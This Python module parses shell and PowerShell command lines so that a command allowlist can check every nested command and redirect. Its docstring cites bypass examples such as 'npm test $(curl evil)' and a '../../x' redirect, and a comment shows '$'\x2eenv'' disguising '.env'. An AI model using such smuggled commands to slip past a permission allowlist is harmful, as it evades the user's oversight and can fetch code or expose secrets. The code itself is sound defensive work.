"""Read a shell command the way a shell does, far enough to judge each part of it.

The allowlist used to split on ``&&``, ``||``, ``;``, ``|`` and newlines, so
``npm test $(curl evil)`` and ``pytest > ../../x`` passed as ``npm test`` and
``pytest``. This finds every simple command in a line, including those inside
``$()``, backticks and parentheses, with its redirects. It understands enough of
POSIX shells and PowerShell for both: the differences only make it more cautious (a
PowerShell escape backtick reads as an unfinished substitution, so that command is
never allowlisted).

It is not a shell. What it cannot follow is reported as ``opaque``, and the caller
asks the user.
"""

from __future__ import annotations

from collections.abc import Iterator
from dataclasses import dataclass, field
from itertools import count

_MAX_DEPTH = 8
#: A backslash before one of these keeps it from meaning anything. Anywhere else it
#: stays, so a Windows path like ``..\\x`` reads as what it names.
_ESCAPABLE = frozenset(" \t;&|<>()'\"`$#\\")


@dataclass
class SimpleCommand:
    """One program with its arguments, as a shell would start it."""

    words: list[str] = field(default_factory=list)
    #: (operator, target), such as (">", "out.txt").
    redirects: list[tuple[str, str]] = field(default_factory=list)
    #: A variable or a command's output decides part of it, so its words cannot be
    #: taken at face value.
    expands: bool = False
    #: What the command before it prints is read in here.
    piped: bool = False
    #: The operators on both sides of it, such as "&&". "": it is the first or last,
    #: or a new line does it.
    before: str = ""
    after: str = ""
    #: The shells inside the shell it runs in, outermost first: ``( )`` starts one, and
    #: ``$( )`` does.
    shells: tuple[int, ...] = ()
    #: Whose rules its words follow: "cmd" or "powershell" for a command given to one
    #: of them, "" for this machine's own shell (shell_reading.py).
    language: str = ""
    #: A line of a here-document that no shell runs: text on its way to a file, or
    #: code for another program.
    written: bool = False
    #: The here-document it reads.
    text: str = ""
    #: Its arguments come from the command before it, as with ``xargs``.
    fed: bool = False
    #: Another way to read a command that is in the list already.
    other_reading: bool = False


@dataclass
class ParsedCommand:
    #: Every simple command, those nested in substitutions included.
    commands: list[SimpleCommand] = field(default_factory=list)
    #: Why it could not be read to the end, or None if it could.
    opaque: str | None = None


#: What runs the lines it is given as commands, so a here-document for one is no text.
_RUNS_ITS_INPUT = frozenset(
    {
        "ash",
        "bash",
        "cmd",
        "dash",
        "eval",
        "fish",
        "ksh",
        "parallel",
        "powershell",
        "pwsh",
        "sh",
        "source",
        "ssh",
        "wsl",
        "xargs",
        "zsh",
    }
)


class _Unreadable(Exception):
    pass


class _Parser:
    def __init__(
        self, text: str, shells: tuple[int, ...], numbers: Iterator[int]
    ) -> None:
        self.text = text
        self.shells = shells
        #: Each shell has a number of its own in the whole line.
        self.numbers = numbers
        self.at = 0
        self.out: list[SimpleCommand] = []
        self.current = SimpleCommand()
        self.word: list[str] | None = None
        self.pending: str | None = None
        #: Commands of this line that read a here-document, and where the text of
        #: the last one ends.
        self.readers: list[SimpleCommand] = []
        self.text_until = 0

    def add(self, piece: str) -> None:
        if self.word is None:
            self.word = []
        self.word.append(piece)

    def end_word(self) -> None:
        if self.word is None:
            return
        text = "".join(self.word)
        self.word = None
        if self.pending is not None:
            self.current.redirects.append((self.pending, text))
            self.pending = None
        else:
            self.current.words.append(text)

    def end_command(self, operator: str = "") -> None:
        self.end_word()
        if self.pending is not None:
            raise _Unreadable(f"nothing follows the redirect {self.pending}")
        if self.current.words or self.current.redirects:
            self.current.after = operator
            self.current.shells = self.shells
            self.current.written = self.at < self.text_until
            self.out.append(self.current)
            if any(sign == "<<" for sign, _ in self.current.redirects):
                self.readers.append(self.current)
        self.current = SimpleCommand(piped=operator in {"|", "|&"}, before=operator)

    def here_documents(self) -> None:
        """At the start of a line: find where the text of the here-documents asked
        for on the last one ends, if no shell is to run it."""

        readers, self.readers = self.readers, []
        if self.at < self.text_until:
            return
        runs = any(
            word.replace("\\", "/").rsplit("/", 1)[-1].lower().removesuffix(".exe")
            in _RUNS_ITS_INPUT
            for item in readers
            for word in item.words
        )
        at = self.at
        for item in readers:
            for sign, target in item.redirects:
                if sign != "<<":
                    continue
                name = target.removeprefix("-")
                start = at
                while at < len(self.text):
                    end = self.text.find("\n", at)
                    end = len(self.text) if end < 0 else end
                    line = self.text[at:end]
                    at = end + 1
                    if (line.lstrip("\t") if name != target else line) == name:
                        item.text += self.text[start : at - len(line) - 1]
                        break
                else:
                    return
        if readers and not runs:
            self.text_until = at

    def nested(self, inner: str) -> None:
        if len(self.shells) >= _MAX_DEPTH:
            raise _Unreadable("substitutions nested too deeply")
        parser = _Parser(inner, (*self.shells, next(self.numbers)), self.numbers)
        parser.run()
        self.out.extend(parser.out)

    def closing_paren(self, start: int) -> int:
        """The index of the ``)`` matching the ``(`` just before ``start``."""

        depth = 1
        at = start
        text = self.text
        while at < len(text):
            char = text[at]
            if char == "\\":
                at += 2
                continue
            if char == "'":
                end = text.find("'", at + 1)
                if end < 0:
                    raise _Unreadable("an unclosed quote")
                at = end + 1
                continue
            if char == '"':
                at = self.closing_double_quote(at + 1) + 1
                continue
            if char == "(":
                depth += 1
            elif char == ")":
                depth -= 1
                if depth == 0:
                    return at
            at += 1
        raise _Unreadable("an unclosed parenthesis")

    def closing_double_quote(self, start: int) -> int:
        at = start
        text = self.text
        while at < len(text):
            char = text[at]
            if char == "\\":
                at += 2
                continue
            if char == '"':
                return at
            at += 1
        raise _Unreadable("an unclosed quote")

    def dollar(self) -> None:
        """A ``$`` at ``self.at``: a substitution or a variable."""

        text = self.text
        following = text[self.at + 1] if self.at + 1 < len(text) else ""
        if following == "(":
            end = self.closing_paren(self.at + 2)
            inner = text[self.at + 2 : end]
            self.nested(inner)
            self.current.expands = True
            self.add("$PWD" if inner.strip() == "pwd" else "$()")
            self.at = end + 1
            return
        if following == "{":
            end = text.find("}", self.at + 2)
            if end < 0:
                raise _Unreadable("an unclosed ${")
            self.current.expands = True
            self.add(text[self.at : end + 1])
            self.at = end + 1
            return
        at = self.at + 1
        while at < len(text) and (text[at].isalnum() or text[at] in "_:"):
            at += 1
        if at == self.at + 1:
            if following and following in "?!@*#$-":
                at += 1
            else:
                # A lone dollar: `grep 'x$'` is quoted, and `echo $` means itself.
                self.add("$")
                self.at += 1
                return
        name = text[self.at : at]
        # PowerShell's name for nowhere, and the one variable that decides nothing.
        if name.lower() != "$null":
            self.current.expands = True
        self.add(name)
        self.at = at

    def backtick(self) -> None:
        end = self.text.find("`", self.at + 1)
        if end < 0:
            raise _Unreadable("an unclosed backtick")
        inner = self.text[self.at + 1 : end]
        self.nested(inner)
        self.current.expands = True
        self.add("$PWD" if inner.strip() == "pwd" else "``")
        self.at = end + 1

    def double_quoted(self) -> None:
        text = self.text
        end = self.closing_double_quote(self.at + 1)
        self.at += 1
        if self.word is None:
            self.word = []
        while self.at < end:
            char = text[self.at]
            if char == "\\" and self.at + 1 < end and text[self.at + 1] in '"\\$`':
                self.add(text[self.at + 1])
                self.at += 2
            elif char == "$":
                self.dollar()
            elif char == "`":
                self.backtick()
            else:
                self.add(char)
                self.at += 1
        self.at = end + 1

    def redirect(self, operator: str) -> None:
        """A redirect at ``self.at``. A word of digits just before it is its fd."""

        if self.word is not None and "".join(self.word) in {"0", "1", "2", "3", "*"}:
            self.word = None
        self.end_word()
        self.at += len(operator)
        text = self.text
        # 2>&1 and >&2 copy a descriptor: no file is involved.
        if operator in {">", "<"} and text[self.at : self.at + 1] == "&":
            at = self.at + 1
            while at < len(text) and (text[at].isdigit() or text[at] == "-"):
                at += 1
            if at > self.at + 1:
                self.at = at
                return
        self.pending = operator

    def run(self) -> None:
        text = self.text
        length = len(text)
        while self.at < length:
            char = text[self.at]
            two = text[self.at : self.at + 2]
            three = text[self.at : self.at + 3]
            if char == "\\":
                following = text[self.at + 1] if self.at + 1 < length else ""
                if following == "\n":
                    self.at += 2
                elif following == "\r" and text[self.at + 2 : self.at + 3] == "\n":
                    self.at += 3
                elif following and following in _ESCAPABLE:
                    self.add(following)
                    self.at += 2
                else:
                    self.add(char)
                    self.at += 1
            elif char in " \t\r":
                self.end_word()
                self.at += 1
            elif char == "\n":
                self.end_command()
                self.at += 1
                if self.readers:
                    self.here_documents()
            elif char == "#" and self.word is None:
                newline = text.find("\n", self.at)
                self.at = length if newline < 0 else newline
            elif char == "'":
                end = text.find("'", self.at + 1)
                if end < 0:
                    raise _Unreadable("an unclosed quote")
                if self.word is None:
                    self.word = []
                self.word.append(text[self.at + 1 : end])
                self.at = end + 1
            elif char == '"':
                self.double_quoted()
            elif char == "$" and text[self.at + 1 : self.at + 2] in {"'", '"'}:
                # $'\x2eenv' is .env: Bash works out what the quotes hold.
                self.current.expands = True
                self.at += 1
                if text[self.at] == "'":
                    self.add("$''")
            elif char == "$":
                self.dollar()
            elif char == "`":
                self.backtick()
            elif three in {"&>>", "<<<"}:
                self.redirect(three)
            elif two in {"&>", ">>", "<<", ">|"}:
                self.redirect(two)
            elif two in {"<(", ">("}:
                self.end_word()
                end = self.closing_paren(self.at + 2)
                self.nested(text[self.at + 2 : end])
                self.current.expands = True
                self.at = end + 1
            elif char in "<>":
                self.redirect(char)
            elif two in {"&&", "||", "|&"}:
                self.end_command(two)
                self.at += 2
            elif char in ";&|":
                self.end_command(char)
                self.at += 1
            elif char == "(":
                self.end_command()
                end = self.closing_paren(self.at + 1)
                self.nested(text[self.at + 1 : end])
                self.at = end + 1
            elif char == ")":
                raise _Unreadable("a ) with nothing to close")
            else:
                self.add(char)
                self.at += 1
        self.end_command()


def parse_command(text: str) -> ParsedCommand:
    """Every simple command in ``text``, or why it could not be read."""

    parser = _Parser(text, (), count(1))
    try:
        parser.run()
    except _Unreadable as cause:
        return ParsedCommand(commands=parser.out, opaque=str(cause))
    return ParsedCommand(commands=parser.out)


__all__ = ["ParsedCommand", "SimpleCommand", "parse_command"]
